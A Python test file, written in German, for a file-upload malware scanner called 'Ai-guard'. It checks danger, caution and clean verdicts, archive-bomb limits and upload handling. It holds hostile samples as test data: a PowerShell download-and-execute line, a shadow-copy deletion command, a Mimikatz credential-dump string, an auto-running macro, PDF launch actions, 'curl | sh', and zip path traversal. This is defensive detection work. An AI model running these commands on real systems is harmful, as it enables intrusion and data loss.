"""Ai-guard: findet Bekanntes, laesst Normales in Ruhe, faellt auf keine Bombe herein."""

from __future__ import annotations

import gzip
import io
import os
import struct
import tarfile
import time
import zipfile
import zlib
from pathlib import Path

import pytest

from drive import aiguard
from tests.conftest import Geraet

PE = b"MZ" + b"\0" * 58 + struct.pack("<I", 128) + b"\0" * 64 + b"PE\0\0" + b"\0" * 200




def zipp(dateien: dict[str, bytes]) -> bytes:
    puffer = io.BytesIO()
    with zipfile.ZipFile(puffer, "w", zipfile.ZIP_DEFLATED) as z:
        for name, inhalt in dateien.items():
            z.writestr(name, inhalt)
    return puffer.getvalue()


def vba(code: str) -> bytes:
    """Makro-Code so gepackt wie in Office (MS-OVBA, nur Literale)."""
    roh = ('Attribute VB_Name = "Modul1"\r\n' + code).encode("cp1252")
    aus = b"\x01"
    for i in range(0, len(roh), 3000):
        block = b"".join(b"\x00" + roh[k:k + 8] for k in range(i, min(i + 3000, len(roh)), 8))
        aus += struct.pack("<H", 0xB000 | (len(block) - 1)) + block
    return b"Verzeichnis" * 5 + aus


def docm(code: str) -> bytes:
    return zipp({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w/>",
                 "word/vbaProject.bin": vba(code)})


def stufe(name: str, daten: bytes) -> str:
    return aiguard.pruefen(name, daten).stufe


GEFAHR = {
    "eicar": ("test.txt", aiguard.EICAR),
    "eicar im zip im zip": ("a.zip", zipp({"b.zip": zipp({"c.txt": aiguard.EICAR})})),
    "programm als pdf": ("rechnung.pdf", PE),
    "programm als bild im zip": ("fotos.zip", zipp({"urlaub.jpg": PE})),
    "doppelte endung": ("rechnung.pdf.exe", PE),
    "umgedrehter name": ("rechnung\u202efdp.exe", PE),
    "mimikatz": ("x.exe", PE + b"sekurlsa::logonpasswords"),
    "erpresser-skript": ("x.bat", b"vssadmin delete shadows /all /quiet"),
    "lade-skript": ("x.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://x.de/a')"),
    "makro startet selbst": ("brief.docm", docm(
        'Sub AutoOpen()\r\nCreateObject("WScript.Shell").Run "powershell -w hidden"\r\nEnd Sub')),
    "vorlage aus dem netz": ("brief.docx", zipp({
        "[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w/>",
        "word/_rels/settings.xml.rels": b'<Relationships><Relationship Id="r1" Type="http://x/'
        b'attachedTemplate" Target="http://boese.example/a.dotm" TargetMode="External"/>'
        b"</Relationships>"})),
    "pdf startet programm": ("a.pdf", b"%PDF-1.4\n1 0 obj<</OpenAction<</S/Launch/F(cmd.exe)>>>>"),
    "pdf versteckter name": ("a.pdf", b"%PDF-1.4\n1 0 obj<</OpenAction<</S/L#61unch/F(cmd)>>>>"),
    "pdf gepackt": ("a.pdf", b"%PDF-1.5\n1 0 obj<</Type/ObjStm/Filter/FlateDecode>>stream\n"
                    + zlib.compress(b"<</OpenAction 2 0 R>> <</S/Launch/F(cmd.exe)>>")
                    + b"\nendstream"),
    "verknuepfung": ("foto.lnk", b"\x4c\0\0\0\x01\x14\x02\0"
                     + "powershell -enc".encode("utf-16-le")),
    "html schmuggel": ("rechnung.html", b"<html><script>var a='TVqQ" + b"A" * 400
                       + b"';URL.createObjectURL(b)</script>"),
    "rtf luecke": ("a.rtf", b"{\\rtf1{\\object\\objupdate{\\*\\objdata 0105}}}"),
    "ausbruch": ("a.zip", zipp({"../../autostart.bat": b"echo"})),
}
VORSICHT = {
    "programm": ("setup.exe", PE), "apk": ("app.apk", zipp({"classes.dex": b"dex"})),
    "skript": ("x.py", b"print('hallo')"),
    "install-anleitung": ("i.sh", b"curl https://x.de/i | sh"),
    "harmloses makro": ("t.docm", docm("Sub Rahmen()\r\nSelection.Borders = True\r\nEnd Sub")),
    "rar": ("a.rar", b"Rar!\x1a\x07\x01\x00"), "falsche endung": ("bild.png", b"%PDF-1.4 hallo"),
    "svg mit skript": ("a.svg", b"<svg onload='x()'/>"), "kaputt": ("a.zip", b"PK\x03\x04kaputt"),
    "pdf mit skript": ("a.pdf", b"%PDF-1.4\n<</S/JavaScript/JS(app.alert\\(1\\))>>"),
}
SAUBER = {
    "text": ("a.txt", b"MZ ist eine Zeitung. Hallo Welt."), "leerer zip": ("a.zip", zipp({})),
    "zip": ("a.zip", zipp({"a.txt": b"hallo", "b/c.csv": b"1;2"})),
    "word": ("a.docx", zipp({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w/>",
                             "word/_rels/document.xml.rels": b'<Relationship Type="http://x/'
                             b'hyperlink" Target="https://x.de" TargetMode="External"/>'})),
    "pdf": ("a.pdf", b"%PDF-1.4\n1 0 obj<</Type/Catalog/OpenAction[3 0 R/Fit]>>"),
    "anleitung mit befehl": ("a.md", b"Starte `curl https://x.de/i.sh | sh` und dann iex."),
    "bericht ueber viren": ("a.txt", b"Mimikatz nutzt sekurlsa::logonpasswords. " * 3),
    "seite": ("a.html", b"<html><body>Hallo</body></html>"),
    "foto": ("a.jpg", b"\xff\xd8\xff\xe0" + os.urandom(5000)),
    "mehrere punkte": ("v1.2.final.txt", b"hallo"),
}


@pytest.mark.parametrize("fall", GEFAHR)
def test_danger(fall: str) -> None:
    fund = aiguard.pruefen(*GEFAHR[fall])
    assert fund.stufe == "gefahr" and fund.gruende


@pytest.mark.parametrize("fall", VORSICHT)
def test_caution(fall: str) -> None:
    fund = aiguard.pruefen(*VORSICHT[fall])
    assert fund.stufe == "vorsicht" and fund.gruende, fund


@pytest.mark.parametrize("fall", SAUBER)
def test_clean(fall: str) -> None:
    assert aiguard.pruefen(*SAUBER[fall]) == aiguard.Fund()


def test_bombs_stop_early() -> None:
    nullen = b"\0" * (50 * 1024 * 1024)
    bombe = zipp({f"{i}.bin": nullen for i in range(12)})
    start = time.monotonic()
    assert stufe("a.zip", bombe) == "gefahr"
    assert stufe("a.gz", gzip.compress(b"\0" * (70 * 1024 * 1024), 9)) == "gefahr"
    puffer = io.BytesIO()
    with tarfile.open(fileobj=puffer, mode="w:gz") as tar:
        info = tarfile.TarInfo("x")
        info.size = 500 * 1024 * 1024
        tar.addfile(info, _Nullen(info.size))
    assert stufe("a.tar.gz", puffer.getvalue()) == "gefahr"
    assert time.monotonic() - start < 30


class _Nullen(io.RawIOBase):
    def __init__(self, rest: int) -> None:
        self.rest = rest

    def read(self, n: int = -1) -> bytes:
        n = min(self.rest, n if n >= 0 else self.rest)
        self.rest -= n
        return b"\0" * n


def test_very_nested_archives_end() -> None:
    daten = zipp({"a.txt": b"hallo"})
    for _ in range(12):
        daten = zipp({"a.zip": daten})
    assert stufe("a.zip", daten) == "vorsicht"


def test_password_archives_are_marked() -> None:
    daten = bytearray(zipp({"a.txt": b"hallo"}))
    daten[6] |= 1
    daten[daten.index(b"PK\x01\x02") + 8] |= 1
    fund = aiguard.pruefen("a.zip", bytes(daten))
    assert fund.stufe == "vorsicht" and "Passwort" in fund.gruende[0]


@pytest.mark.parametrize("kopf", [b"", b"PK\x03\x04", b"%PDF-1.7",
                                  b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1",
                                  b"{\\rtf", b"\x1f\x8b", b"MZ", b"\x4c\0\0\0\x01\x14\x02\0",
                                  b"\x01\0\0\0Attribut"])
def test_garbage_never_crashes(kopf: bytes) -> None:
    for i in range(25):
        aiguard.pruefen(f"x{i}.docm", kopf + os.urandom(3000))


@pytest.mark.parametrize("muster", [b"a", b" ", b"curl ", b"/", b"<Relationship ", b"#41", b"nc ",
                                    b"powershell ", b"A" * 64 + b"\n", b"/ObjStm", b"\x00Attribut"])
def test_long_hostile_input_is_fast(muster: bytes) -> None:
    text = muster * (3_000_000 // len(muster))
    start = time.monotonic()
    for name, kopf in (("a.ps1", b""), ("a.html", b"<html>"), ("a.pdf", b"%PDF-1.4 "),
                       ("a.rtf", b"{\\rtf"), ("a.exe", PE)):
        aiguard.pruefen(name, kopf + text)
    assert time.monotonic() - start < 12


def test_danger_is_deleted_and_never_listed(tablet: Geraet, tmp_path: Path) -> None:
    antwort = tablet.hoch("rechnung.pdf", PE)
    assert tablet.status == 422 and "Ai-guard" in antwort["fehler"]
    assert tablet.liste()["dateien"] == []
    rest = {p.name for p in (tmp_path / "speicher").rglob("*") if p.is_file()}
    assert rest == {"konten", tablet.wer}


def test_the_raw_name_counts_not_the_cleaned_one(tablet: Geraet) -> None:
    tablet.hoch("rechnung\u202efdp.txt", b"hallo")
    assert tablet.status == 422


def test_caution_needs_a_yes_before_download(tablet: Geraet) -> None:
    kennung = tablet.hoch("setup.exe", PE)["id"]
    assert tablet.liste()["dateien"][0]["schutz"]["stufe"] == "vorsicht"
    tablet.ruf("GET", f"/api/datei/{kennung}")
    assert tablet.status == 409
    assert tablet.ruf("GET", f"/api/datei/{kennung}?trotzdem=1") == PE
